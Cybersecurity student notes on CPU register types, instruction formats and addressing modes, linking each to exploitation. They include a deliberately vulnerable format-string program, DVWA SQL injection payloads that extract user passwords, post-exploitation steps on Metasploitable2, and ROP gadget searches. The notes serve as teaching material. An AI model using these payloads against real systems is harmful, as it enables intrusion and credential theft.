# Types of Registers — Cybersecurity Student Notes

### Based on: Computer Organization & Architecture — Registers Deep Dive

> **Prerequisite:** Von Neumann Architecture (previous notes)
> **Next Topic:** Instruction Fetch-Decode-Execute Cycle, ALU connectivity
> **Lab Targets:** GDB register inspection, buffer overflow via register control, ROP exploitation

---

## Table of Contents

1. [Memory & Word — Foundational Concepts](#1-memory--word--foundational-concepts)
2. [How Register Size Is Determined](#2-how-register-size-is-determined)
3. [Address Register (MAR)](#3-address-register-mar)
4. [Data Register (MDR/MBR)](#4-data-register-mdrmdr)
5. [Accumulator (AC)](#5-accumulator-ac)
6. [Program Counter (PC)](#6-program-counter-pc)
7. [Instruction Register (IR)](#7-instruction-register-ir)
8. [Temporary Register (TR)](#8-temporary-register-tr)
9. [Input & Output Registers (INPR / OUTR)](#9-input--output-registers-inpr--outr)
10. [Complete Register Size Summary Table](#10-complete-register-size-summary-table)
11. [Instruction Format Deep Dive](#11-instruction-format-deep-dive)
12. [Addressing Modes — Direct vs Indirect](#12-addressing-modes--direct-vs-indirect)
13. [Cybersecurity: Attacking via Registers](#13-cybersecurity-attacking-via-registers)
14. [Practical Labs](#14-practical-labs)
15. [Real x86-64 Register Mapping](#15-real-x86-64-register-mapping)

---

## 1. Memory & Word — Foundational Concepts

Before understanding registers, you must understand how memory is organized, because **register sizes are derived directly from memory parameters.**

### Memory Specification: `4096 × 16`

This notation is the standard way to describe a memory unit:

```
Memory = Number_of_Words × Bits_per_Word
       = 4096            × 16

       = 4096 addressable locations
         each holding 16 bits of data
```

### What Is a "Word"?

A **word** is the natural unit of data that a CPU processes in one operation. Unlike a byte (always 8 bits), a word size depends on the architecture:

| Architecture                 | Word Size         | Example       |
| ---------------------------- | ----------------- | ------------- |
| 8-bit (old microcontrollers) | 8 bits = 1 byte   | Intel 8085    |
| 16-bit (our course example)  | 16 bits = 2 bytes | Intel 8086    |
| 32-bit                       | 32 bits = 4 bytes | x86 (IA-32)   |
| 64-bit (modern PCs)          | 64 bits = 8 bytes | x86-64, ARM64 |

> **Security relevance:** A 32-bit system can address a maximum of 2³² = 4GB RAM. A 64-bit system can address 2⁶⁴ = ~18.4 exabytes. The **word size determines the size of pointers** — and pointer size is fundamental to how buffer overflows are crafted.

### Memory Address Space Calculation

```
Number of words = 4096 = 2¹²

This means we need 12 bits to address every word:
  Address 0    = 000000000000
  Address 1    = 000000000001
  Address 2    = 000000000010
  ...
  Address 4095 = 111111111111
                 ↑↑↑↑↑↑↑↑↑↑↑↑
                 12 binary digits = 12-bit address bus
```

---

## 2. How Register Size Is Determined

This is the key rule from this lecture:

```
┌──────────────────────────────────────────────────────────┐
│  Register size = the size of the thing it stores        │
│                                                          │
│  Stores an ADDRESS?  → size = number of address bits    │
│  Stores DATA/WORD?   → size = word size (bits per word) │
└──────────────────────────────────────────────────────────┘
```

For our example memory `4096 × 16`:

- **Address size = 12 bits** (because 2¹² = 4096 words)
- **Data/Word size = 16 bits** (each word is 16 bits)

Every register's size falls into one of these two categories.

---

## 3. Address Register (MAR)

**Full name:** Memory Address Register
**Purpose:** Holds the **memory address** that the CPU wants to read from or write to.

### How It Works

```
CPU wants data from address 450:

  CPU → puts 450 into MAR → Memory bus carries address → Memory decodes it
      → fetches data from location 450 → puts data on data bus
      → CPU reads data bus into MDR
```

### Size Calculation

```
Memory has 4096 = 2¹² words
→ Need 12 bits to represent any address
→ MAR size = 12 bits

MAR: [ bit11 | bit10 | bit9 | bit8 | bit7 | bit6 | bit5 | bit4 | bit3 | bit2 | bit1 | bit0 ]
              ← ← ← ← ← ← ← ← 12 bits → → → → → → → → →
```

### Security Relevance of MAR

- **Address Bus Width = Attack Surface Width:** On 32-bit systems, MAR is 32 bits → attacker needs to fit a 4-byte address into overflow payload. On 64-bit, it's 8 bytes, but only 48 bits are currently used (canonical addresses).

- **ASLR works by randomizing what goes into MAR:** When the OS loads a program, it randomizes the base addresses. Every time MAR is loaded with a function address, that address is different per run. Attackers must **leak** a valid address to break ASLR.

- **Canonical Address Check (x86-64):** 64-bit MAR must hold "canonical" addresses — bits 48–63 must all be copies of bit 47. Violating this causes a General Protection Fault (#GP). This is why x86-64 exploits require more careful address crafting.

```python
# Non-canonical address (INVALID on x86-64):
0xDEADBEEFDEADBEEF  # bits 48-63 are not sign-extended from bit 47

# Canonical address (VALID):
0x00007FFEDEADBEEF  # upper bits are 0 (user space)
0xFFFF800000000000  # upper bits are 1 (kernel space)
```

---

## 4. Data Register (MDR/MBR)

**Full name:** Memory Data Register / Memory Buffer Register
**Purpose:** Temporarily holds **data being transferred to or from memory**.

### How It Works

```
READ operation:
  CPU sets MAR = address → Memory fetches word → word goes into MDR → CPU reads MDR

WRITE operation:
  CPU puts data into MDR → CPU sets MAR = address → Memory writes MDR content to [MAR]
```

### Size Calculation

```
Each word in memory = 16 bits
→ MDR must be able to hold one complete word
→ MDR size = 16 bits

MDR: [ bit15 | bit14 | ... | bit1 | bit0 ]
              ← ← ← 16 bits → → →
```

### Security Relevance of MDR

- **Data in transit through MDR is a target** for hardware-level attacks (DMA, bus snooping).
- **Cold Boot Attack:** After power-off, DRAM retains data for seconds to minutes. The content that was in MDR and RAM can be read by freezing the RAM chips and reading them in another machine. This has been used to extract **encryption keys** from running systems.
- **Rowhammer** can corrupt data that passes through MDR — flipping bits in memory affects what MDR receives.

---

## 5. Accumulator (AC)

**Full name:** Accumulator
**Purpose:** Stores **intermediate results** from ALU operations. The primary working register.

### How It Works

```
Example: C = A + B

Step 1: Load A from memory → A goes into Accumulator (AC = A)
Step 2: ADD B from memory → ALU adds AC + B, result back into AC (AC = A+B)
Step 3: Store AC into memory location of C
```

```
Memory[A] ──▶ ┌────────────┐
              │    ALU     │ ──▶ AC = result
Memory[B] ──▶ └────────────┘
```

### Size Calculation

```
Accumulator stores data (ALU output = word-sized)
→ AC size = word size = 16 bits
```

### Why Accumulator Is Security-Critical

The AC is the **most-read, most-written** register in a program. It holds:

- Decrypted data in transit
- Password comparison results
- Authentication check results
- Return values from functions (in x86: `EAX/RAX` IS the accumulator)

**Timing side-channel attacks** work by measuring how long operations on the accumulator take, inferring the secret data inside it (e.g., breaking AES key byte-by-byte).

**In x86, RAX is the accumulator:**

```asm
; Authentication check in assembly:
call    check_password   ; returns 0 (fail) or 1 (success) in EAX/RAX
test    eax, eax         ; test if EAX == 0
jz      access_denied    ; jump if zero (failed)
jmp     grant_access     ; else: success
```

**Attack:** If you can patch the binary to `nop` out the `jz` instruction, or flip the logic, you bypass authentication. This is what software cracking does at the assembly level.

---

## 6. Program Counter (PC)

**Full name:** Program Counter
**Also called:** Instruction Pointer (IP/EIP/RIP in x86)

**Purpose:** Holds the **memory address of the NEXT instruction to be fetched**.

### How It Works

```
Memory layout:
  Address 1000 → Instruction I1
  Address 1001 → Instruction I2
  Address 1002 → Instruction I3

Execution sequence:
  PC = 1000 → Fetch I1 → PC auto-increments to 1001
  PC = 1001 → Fetch I2 → PC auto-increments to 1002
  PC = 1002 → Fetch I3 → ...

Key rule: PC always points to the NEXT instruction, not the current one.
```

### Size Calculation

```
PC stores an ADDRESS (address of next instruction)
Memory has 2¹² = 4096 addresses
→ PC size = 12 bits
```

### WHY PC IS THE MOST IMPORTANT REGISTER IN SECURITY

> **Controlling the Program Counter = Controlling the Entire Program.**
> Every major memory corruption exploit ultimately aims to control EIP/RIP (x86 name for PC).

#### PC in x86-64: RIP Register

```
8-bit:   IP   (Instruction Pointer)
16-bit:  IP
32-bit:  EIP  (Extended Instruction Pointer)
64-bit:  RIP  (64-bit Instruction Pointer)
```

#### How Buffer Overflow Hijacks the PC

```
Stack layout during function call:
┌─────────────────────────────┐  ← High address
│   Caller's stack frame      │
├─────────────────────────────┤
│   Return Address (saved PC) │  ← When function returns, this goes into RIP
├─────────────────────────────┤
│   Saved RBP                 │
├─────────────────────────────┤
│   char buffer[64]           │  ← Buffer starts here
├─────────────────────────────┤  ← Low address (RSP)

If attacker writes 100 bytes into buffer[64]:
  Bytes  0-63: Fill buffer      → AAAAAAAAAAAAA...
  Bytes 64-71: Overwrite RBP    → BBBBBBBB
  Bytes 72-79: Overwrite Return Address → \xef\xbe\xad\xde (attacker's address)

When function returns:
  CPU pops return address into RIP
  RIP = 0xDEADBEEF (attacker's address)
  CPU jumps there → attacker's shellcode executes!
```

#### Branch Instructions Change PC

```asm
JMP  label    ; PC = label (unconditional)
JZ   label    ; PC = label if Zero Flag set
CALL func     ; PUSH PC onto stack, then PC = func
RET           ; POP from stack into PC ← THIS IS WHAT ROP ABUSES
```

**ROP (Return-Oriented Programming) abuses `RET`:**
Each `RET` pops the top of the stack into RIP. If attackers control the stack, they control every `RET` → they chain "gadgets" to build arbitrary computation without injecting any new code.

---

## 7. Instruction Register (IR)

**Full name:** Instruction Register
**Purpose:** Holds the **currently executing instruction** — the instruction that was just fetched from memory.

### Instruction Format (16-bit example)

```
Bit:  15  | 14  13  12  | 11  10  9  8  7  6  5  4  3  2  1  0
      ─────┼─────────────┼──────────────────────────────────────
      I    |   Opcode    |            Operand (Address)
      (1b) |   (3 bits)  |            (12 bits)
```

| Field                | Bits                | Purpose                                        |
| -------------------- | ------------------- | ---------------------------------------------- |
| **I (Indirect bit)** | Bit 15 (MSB)        | 0 = Direct addressing, 1 = Indirect addressing |
| **Opcode**           | Bits 14–12 (3 bits) | Which operation: ADD, SUB, LDA, STA, etc.      |
| **Operand**          | Bits 11–0 (12 bits) | Memory address where data is located           |

### Why 3-bit Opcode?

```
3 bits → 2³ = 8 possible operations
  000 = AND
  001 = ADD
  010 = LDA (Load Accumulator)
  011 = STA (Store Accumulator)
  100 = BUN (Branch Unconditionally)
  101 = BSA (Branch and Save Return Address)
  110 = ISZ (Increment and Skip if Zero)
  111 = (reserved or I/O operations)
```

### Size Calculation

```
IR holds a complete instruction
Instruction size = word size = 16 bits
→ IR size = 16 bits
```

### Security Relevance of IR

- **Disassemblers** (IDA Pro, Ghidra, objdump) reverse-engineer machine code by reading raw bytes and interpreting them as instruction formats — exactly what IR does in hardware.
- **Opcode injection:** If you can write to memory that gets fetched into IR, you control what instruction executes. This is shellcode — raw opcodes crafted to perform malicious operations.
- **Instruction decoding exploits:** Some CPU vulnerabilities involve feeding malformed instructions to IR that cause undefined behavior (privilege escalation in some historical bugs).

#### Reading Real IR Content with GDB

```bash
gdb ./program
(gdb) break main
(gdb) run
(gdb) x/10i $rip      # Examine 10 instructions at RIP (current IR content)
# Output:
# 0x401126 <main>:    push   rbp
# 0x401127 <main+1>:  mov    rbp,rsp
# 0x40112a <main+4>:  sub    rsp,0x50
```

---

## 8. Temporary Register (TR)

**Full name:** Temporary Register
**Purpose:** Stores **intermediate data during multi-step operations**. A scratchpad.

### Use Cases

```
Example: Swap two values (A ↔ B)
  Step 1: TR ← A    (save A temporarily)
  Step 2: A  ← B    (overwrite A with B)
  Step 3: B  ← TR   (restore original A into B)

Example: Multi-operand ALU operation
  Step 1: Load operand1 → AC
  Step 2: Load operand2 → TR
  Step 3: ALU performs AC op TR → result in AC
```

### Size Calculation

```
TR stores data
→ TR size = word size = 16 bits
```

### Security Relevance

- Temporary registers can hold **keys, passwords, or sensitive data** mid-computation.
- **Register dump after crash/exception:** When a program crashes, OS dumps register state. If TR held a password/key at crash time, it appears in the crash dump → **information disclosure**.
- In x86, registers like `RCX`, `RDX`, `R8`–`R11` serve as temporaries. **ABI (Application Binary Interface)** defines which registers a function can freely overwrite (caller-saved) vs. must preserve (callee-saved). Exploits must respect ABI when building ROP chains.

---

## 9. Input & Output Registers (INPR / OUTR)

**Input Register (INPR):**

- Receives data from **input devices** (keyboard, mouse, serial port)
- Size: 8 bits (in this example — one character from keyboard = 1 byte = 8 bits)
- Data path: `Input Device → INPR → Accumulator / ALU`

**Output Register (OUTR):**

- Holds data to be sent to **output devices** (monitor, printer)
- Size: 8 bits
- Data path: `ALU / Accumulator → OUTR → Output Device`

```
┌─────────────┐     ┌──────┐     ┌─────┐     ┌──────┐     ┌─────────────┐
│  Keyboard   │────▶│ INPR │────▶│ ALU │────▶│ OUTR │────▶│   Monitor   │
└─────────────┘     └──────┘     └─────┘     └──────┘     └─────────────┘
   8-bit char         8-bit        process      8-bit         display
```

> **Note:** INPR/OUTR are 8 bits in our 16-bit example because they interface with character-based I/O (ASCII = 8 bits). The word size doesn't force them to be 16 bits.

### Security Relevance of I/O Registers

- **Keyloggers** intercept data at INPR level (kernel driver hooks the keyboard input before it reaches INPR or just after).
- **I/O Port Attacks:** In x86, `IN` and `OUT` instructions directly access hardware I/O registers. Only privileged (Ring 0 / kernel) code can use them. If a kernel exploit grants Ring 0 access, attacker can directly manipulate hardware via I/O ports.

```asm
; x86 I/O instructions (Ring 0 only):
IN  AL, 0x60    ; Read from keyboard controller port (get keypress)
OUT 0x43, AL    ; Write to PIT (Programmable Interval Timer)
```

- **Side-channel via output timing:** Measuring how long it takes data to appear in OUTR can leak information about the computation (timing side-channel).

---

## 10. Complete Register Size Summary Table

Using memory specification `4096 × 16`:

| Register    | Full Name               | Stores               | Size        | Why?                         |
| ----------- | ----------------------- | -------------------- | ----------- | ---------------------------- |
| **MAR**     | Memory Address Register | Address              | **12 bits** | 2¹² = 4096 words             |
| **MDR/MBR** | Memory Data Register    | Data (word)          | **16 bits** | Word size = 16 bits          |
| **AC**      | Accumulator             | Data (intermediate)  | **16 bits** | Word size = 16 bits          |
| **PC**      | Program Counter         | Address (next instr) | **12 bits** | Must address any instruction |
| **IR**      | Instruction Register    | Full instruction     | **16 bits** | Instruction = 1 word         |
| **TR**      | Temporary Register      | Data (temporary)     | **16 bits** | Word size = 16 bits          |
| **INPR**    | Input Register          | Input data           | **8 bits**  | Character I/O (ASCII)        |
| **OUTR**    | Output Register         | Output data          | **8 bits**  | Character I/O (ASCII)        |

### The Rule Summarized

```
┌─────────────────────────────────────────────────┐
│  Stores ADDRESS → size = log₂(memory words)     │
│  Stores DATA    → size = bits per word           │
│  Stores I/O     → size = I/O device data width  │
└─────────────────────────────────────────────────┘
```

---

## 11. Instruction Format Deep Dive

### The 16-bit Instruction Format

```
┌────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┬────┐
│ 15 │ 14 │ 13 │ 12 │ 11 │ 10 │  9 │  8 │  7 │  6 │  5 │  4 │  3 │  2 │  1 │  0 │
├────┼────┴────┴────┼────┴────┴────┴────┴────┴────┴────┴────┴────┴────┴────┴────┤
│ I  │   OPCODE    │                    OPERAND (ADDRESS)                        │
│(1b)│   (3 bits)  │                      (12 bits)                              │
└────┴─────────────┴────────────────────────────────────────────────────────────┘
  MSB                                                                         LSB
```

### Decoding an Instruction

**Example instruction stored in IR: `1 001 000111000010` (binary)**

```
Bit 15 (I)      = 1          → Indirect addressing
Bits 14-12      = 001        → Opcode 001 = ADD
Bits 11-0       = 000111000010 → Operand = address 450 (decimal)

Meaning: ADD the value found at the address stored at location 450
(Because I=1, it's indirect: go to 450, get another address, go there for data)
```

### Real x86 Instruction Encoding (comparison)

Modern x86 instructions are variable-length (1 to 15 bytes):

```
ADD EAX, EBX:
  Opcode byte: 0x01
  ModRM byte:  0xD8  (specifies registers EAX and EBX)

MOV EAX, [0x08048000]:
  Opcode:   0x8B
  ModRM:    0x05
  Address:  0x00 0x80 0x04 0x08  (little-endian: 0x08048000)
```

Understanding instruction encoding is essential for:

- **Shellcode writing** — hand-crafting bytes that form valid instructions
- **Disassembly** — Ghidra/IDA interpret bytes as instructions
- **Anti-disassembly tricks** — malware places bytes that confuse disassemblers (overlapping instructions, junk bytes)

---

## 12. Addressing Modes — Direct vs Indirect

The **I bit** (bit 15) in IR controls how the operand is interpreted:

### Direct Addressing (I = 0)

```
Instruction: ADD 450  (I=0)

Step 1: Go to memory address 450
Step 2: Read the value there (say, value = 37)
Step 3: AC = AC + 37

Diagram:
  IR [ADD | 450] ──▶ Memory[450] = 37 ──▶ AC = AC + 37
                      ↑
                      Data is directly here
```

### Indirect Addressing (I = 1)

```
Instruction: ADD 450  (I=1)

Step 1: Go to memory address 450
Step 2: Read the VALUE there (say, 1002) — this is ANOTHER ADDRESS
Step 3: Go to memory address 1002
Step 4: Read the value there (say, 99)
Step 5: AC = AC + 99

Diagram:
  IR [ADD | 450] ──▶ Memory[450] = 1002 ──▶ Memory[1002] = 99 ──▶ AC = AC + 99
                      ↑                        ↑
                      Pointer                  Actual data
```

### All Common Addressing Modes (for deeper study)

| Mode                  | How Operand Is Found               | C Analogy        |
| --------------------- | ---------------------------------- | ---------------- |
| **Immediate**         | Value IS in the instruction        | `x = 5;`         |
| **Direct**            | Instruction has the address        | `x = arr[450];`  |
| **Indirect**          | Instruction has address of address | `x = *ptr;`      |
| **Register**          | Value is in a register             | `x = eax;`       |
| **Register Indirect** | Register holds the address         | `x = *eax;`      |
| **Indexed**           | Base address + index register      | `x = arr[i];`    |
| **Base + Offset**     | Base register + constant offset    | `x = obj.field;` |

### Security: Addressing Mode Exploits

**Pointer dereference vulnerabilities map directly to indirect addressing:**

```c
// Indirect addressing in C:
int *ptr = (int *)user_input;  // User controls ptr value
int val = *ptr;                 // Dereferences to arbitrary memory location

// If user_input = address of kernel memory → info leak
// If user_input = address of attacker-controlled data → may affect behavior
```

**Format String Attack abuses indirect addressing:**

```c
printf(user_input);   // VULNERABLE

// User enters: %s%s%s%x%x%x
// printf reads "arguments" from the stack (indirect via stack pointer)
// %x → reads and prints next stack value as hex → MEMORY LEAK
// %n → WRITES the number of bytes printed to the address on stack → ARBITRARY WRITE
```

---

## 13. Cybersecurity: Attacking via Registers

### The Register Attack Surface Map

```
┌─────────────────────────────────────────────────────────────────────┐
│                    REGISTER ATTACK SURFACE                          │
│                                                                     │
│  PC / RIP  ←──── PRIMARY TARGET (control = game over)             │
│       ↑                                                             │
│       │ overwritten by                                              │
│       │                                                             │
│  Stack Return Address ←── Buffer overflow / ROP chain              │
│                                                                     │
│  AC / RAX  ←──── Return value (auth bypass if corrupted)           │
│                                                                     │
│  MAR       ←──── Pointer corruption → arbitrary read/write         │
│                                                                     │
│  IR        ←──── Shellcode injection targets (bypassing NX → ROP)  │
│                                                                     │
│  INPR      ←──── Input interception (keyloggers)                   │
│                                                                     │
│  OUTR      ←──── Output interception / timing side-channel         │
└─────────────────────────────────────────────────────────────────────┘
```

### Key Register-Level Attacks

#### 1. EIP/RIP Hijacking (Buffer Overflow)

Already covered in depth — overwrite the saved PC on the stack.

#### 2. Return Value Manipulation (RAX)

```asm
; Function that checks password:
check_pass:
    ; ... comparison logic ...
    mov eax, 0       ; 0 = failure
    ret

; Patch to:
    mov eax, 1       ; 1 = success (binary patching = cracking)
    ret
```

#### 3. GOT/PLT Hijacking (MAR-level attack)

The Global Offset Table (GOT) stores addresses of dynamically-linked functions. If an attacker overwrites a GOT entry, the next call to that function jumps to attacker code.

```
Normal: call printf → PLT stub → GOT[printf] = 0x7f... (libc) → printf code
Attack: overwrite GOT[printf] = 0xDEAD → call printf → attacker code!
```

#### 4. Register Poisoning via Format String

```c
int auth = 0;
printf(user_input);    // %n writes to auth if stack-aligned correctly
// auth is now non-zero → authentication bypassed!
```

#### 5. Register State Leakage

```c
// Uninitialized register/variable:
int result;            // Stack variable, not initialized
// Contains whatever was in that memory from previous function!
// If previous function stored a password there...
printf("%d", result);  // Leaks previous function's data
```

---

## 14. Practical Labs

### Lab 1: Inspect All Registers Live with GDB

```bash
# Create and compile test program
cat > /tmp/regs.c << 'EOF'
#include <stdio.h>
int add(int a, int b) {
    int result = a + b;
    return result;
}
int main() {
    int x = 10, y = 20;
    int z = add(x, y);
    printf("Result: %d\n", z);
    return 0;
}
EOF

gcc -g -o /tmp/regs /tmp/regs.c -fno-stack-protector

gdb /tmp/regs
```

```gdb
(gdb) break add
(gdb) run
(gdb) info registers          # See ALL registers: rax, rbx, rcx, rdx, rsi, rdi, rsp, rbp, rip
(gdb) print $rip              # Print instruction pointer
(gdb) print $rsp              # Print stack pointer
(gdb) x/8gx $rsp             # Examine 8 giant (8-byte) hex values at stack top
(gdb) disassemble             # Show current function disassembly
(gdb) ni                      # Next instruction — watch RIP change!
(gdb) info registers rax      # Watch accumulator (return value register)
(gdb) finish                  # Run to end of function
(gdb) print $rax              # Should be 30 (10+20) — result in accumulator!
```

**What to observe:**

- RIP increments with each instruction (PC behavior)
- RAX holds 30 after `add()` returns (accumulator behavior)
- RSP decrements when entering a function (stack grows down)
- RBP is stable within a function (base pointer)

---

### Lab 2: Observe the Instruction Register (IR) Equivalent

```bash
# See raw opcodes (what goes into IR):
objdump -d /tmp/regs | grep -A 20 "<add>:"

# Example output:
# 0000000000401126 <add>:
#   401126:  55              push   rbp          ← 1 byte opcode: 0x55
#   401127:  48 89 e5        mov    rbp,rsp      ← 3 byte instruction
#   40112a:  89 7d fc        mov    DWORD PTR [rbp-0x4],edi
#   40112d:  89 75 f8        mov    DWORD PTR [rbp-0x8],esi
#   401130:  8b 55 fc        mov    edx,DWORD PTR [rbp-0x4]
#   401133:  8b 45 f8        mov    eax,DWORD PTR [rbp-0x8]
#   401136:  01 d0           add    eax,edx      ← ADD opcode: 0x01
#   401138:  89 45 f4        mov    DWORD PTR [rbp-0xc],eax
#   40113b:  8b 45 f4        mov    eax,DWORD PTR [rbp-0xc]
#   40113e:  5d              pop    rbp
#   40113f:  c3              ret                 ← RET opcode: 0xC3
```

**Security insight:** The final `0xC3` is the RET instruction. In ROP exploitation, tools like `ROPgadget` search for `0xC3` bytes preceded by useful instructions. Every `C3` byte is a potential ROP gadget endpoint.

```bash
# Find ROP gadgets:
pip install ROPgadget
ROPgadget --binary /tmp/regs --rop
```

---

### Lab 3: Addressing Mode Demonstration

```bash
cat > /tmp/addr_modes.c << 'EOF'
#include <stdio.h>
int data[5] = {10, 20, 30, 40, 50};

int main() {
    int i = 2;

    // Direct addressing equivalent:
    int direct = data[2];        // Fixed address at compile time

    // Indirect addressing equivalent:
    int *ptr = &data[2];
    int indirect = *ptr;         // Via pointer (indirect)

    // Indexed addressing equivalent:
    int indexed = data[i];       // Base + index register

    printf("Direct: %d, Indirect: %d, Indexed: %d\n",
           direct, indirect, indexed);
    return 0;
}
EOF

gcc -g -o /tmp/addr_modes /tmp/addr_modes.c

# Disassemble to see how C addressing maps to assembly addressing modes:
objdump -d /tmp/addr_modes | grep -A 40 "<main>"
```

---

### Lab 4: Format String — Reading Register/Stack Contents

```bash
cat > /tmp/fmtstr.c << 'EOF'
#include <stdio.h>
int main() {
    int secret = 0xDEADBEEF;   // Sensitive data on stack
    char buf[64];
    printf("Enter name: ");
    fgets(buf, sizeof(buf), stdin);
    printf(buf);                 // VULNERABLE: no format specifier!
    return 0;
}
EOF

gcc -o /tmp/fmtstr /tmp/fmtstr.c -fno-stack-protector -no-pie

# Test: normal input
echo "hello" | /tmp/fmtstr

# Test: format string attack — read stack values (where secret lives!)
echo "%x %x %x %x %x %x %x %x %x %x" | /tmp/fmtstr
# Output: a series of hex values — one of them will be DEADBEEF!

# Find which position:
for i in $(seq 1 20); do
    echo "Offset $i: $(echo "%$i\$x" | /tmp/fmtstr)"
done
```

**What's happening:** `%x` tells printf to read the next "argument" from the stack (via RSI, RDX, RCX, R8, R9 registers, then stack). This is **reading register and stack contents without permission** — an info leak.

---

### Lab 5: DVWA — SQL Injection Targeting Database Registers/Buffers

```
URL: http://192.168.100.x/dvwa/vulnerabilities/sqli/
Security: LOW

# Test 1 — see if injectable:
Input: '
Error? → Injectable!

# Test 2 — find number of columns:
Input: ' ORDER BY 1-- -
Input: ' ORDER BY 2-- -   (keep incrementing until error)

# Test 3 — UNION SELECT to extract data:
Input: ' UNION SELECT 1,2-- -
Input: ' UNION SELECT user(),database()-- -
Input: ' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=database()-- -
Input: ' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='users'-- -
Input: ' UNION SELECT user,password FROM users-- -
```

---

### Lab 6: Metasploitable2 — PostExploit Register Inspection

```bash
# After getting Meterpreter shell:
meterpreter > shell
# Now you have bash on victim

# Check CPU/register info:
cat /proc/cpuinfo
cat /proc/meminfo

# Find processes and their register states:
cat /proc/1/maps            # Memory map of process 1
cat /proc/self/maps         # Memory map of current process

# Use GDB remotely (if GDB available on victim):
ps aux | grep apache
gdb -p <apache_pid>         # Attach to running process
(gdb) info registers        # Dump ALL registers of running web server!
```

---

## 15. Real x86-64 Register Mapping

This maps the course's theoretical registers to what you'll see in GDB on a real 64-bit Linux system:

| Course Register           | x86-64 Name                         | Size   | Notes                         |
| ------------------------- | ----------------------------------- | ------ | ----------------------------- |
| PC (Program Counter)      | **RIP**                             | 64-bit | Most important for exploits   |
| AC (Accumulator)          | **RAX**                             | 64-bit | Return values, arithmetic     |
| MAR (Memory Address)      | **RSI, RDI, R8-R15**                | 64-bit | Function arguments (pointers) |
| MDR (Memory Data)         | Memory bus (no direct register)     | —      | Data in transit               |
| IR (Instruction Register) | Internal CPU (not directly visible) | 64-bit | See via `x/i $rip`            |
| SP (Stack Pointer)        | **RSP**                             | 64-bit | Top of stack                  |
| BP (Base Pointer)         | **RBP**                             | 64-bit | Bottom of stack frame         |
| TR (Temporary)            | **RCX, RDX, R8-R11**                | 64-bit | Caller-saved temporaries      |
| INPR                      | Kernel I/O buffers                  | —      | Keyboard driver, `/dev/input` |
| OUTR                      | Kernel I/O buffers                  | —      | Display driver, framebuffer   |

### x86-64 Register Sub-sizes

```
64-bit: RAX   (full 64 bits)
32-bit: EAX   (lower 32 bits of RAX)
16-bit:  AX   (lower 16 bits of EAX)
 8-bit:  AH   (bits 8-15 of AX)
 8-bit:  AL   (bits 0-7  of AX)  ← lowest byte (like our 8-bit INPR/OUTR)

In GDB:
(gdb) print $rax     # 64-bit
(gdb) print $eax     # 32-bit portion
(gdb) print $ax      # 16-bit portion
(gdb) print $al      # 8-bit portion
```

### x86-64 Calling Convention (System V AMD64 ABI)

Arguments to functions are passed in registers — not just stack:

```
Argument 1 → RDI
Argument 2 → RSI
Argument 3 → RDX
Argument 4 → RCX
Argument 5 → R8
Argument 6 → R9
7+ args    → Stack

Return value → RAX (and RDX for 128-bit returns)
```

**Security relevance:** When building ROP chains, you need to control these registers to pass arguments to functions like `system("/bin/sh")`:

- Need `RDI = address of "/bin/sh"` string
- Then `CALL system`

This requires finding gadgets like `pop rdi; ret` to load values into RDI.

```bash
# Find "pop rdi; ret" gadget:
ROPgadget --binary /bin/ls --rop | grep "pop rdi"
# 0x0000000000403c6b : pop rdi ; ret   ← use this address in ROP chain!
```

---

## Quick Reference: Register → Attack → Defense

| Register                    | If Attacker Controls It          | Defense                              |
| --------------------------- | -------------------------------- | ------------------------------------ |
| **PC / RIP**                | Arbitrary code execution         | ASLR, CFI, shadow stack              |
| **RSP**                     | Stack pivot → new ROP stack      | ASLR, stack canary                   |
| **RAX**                     | Fake return values (auth bypass) | Code review, CFI                     |
| **RDI/RSI**                 | Control function arguments       | Input validation, safe APIs          |
| **MAR-equivalent pointers** | Arbitrary read/write             | Bounds checking, ASAN                |
| **IR-equivalent (code)**    | Execute shellcode                | NX/DEP, W^X                          |
| **INPR**                    | Keylog input                     | Endpoint security, process isolation |

---

_Notes — Computer Architecture: Types of Registers | Cybersecurity Perspective_
_Practice environment: Kali Linux + Metasploitable2 + personal web apps_
_Tools: GDB/PEDA, pwntools, ROPgadget, objdump, Ghidra_
_All labs for authorized/personal systems only._
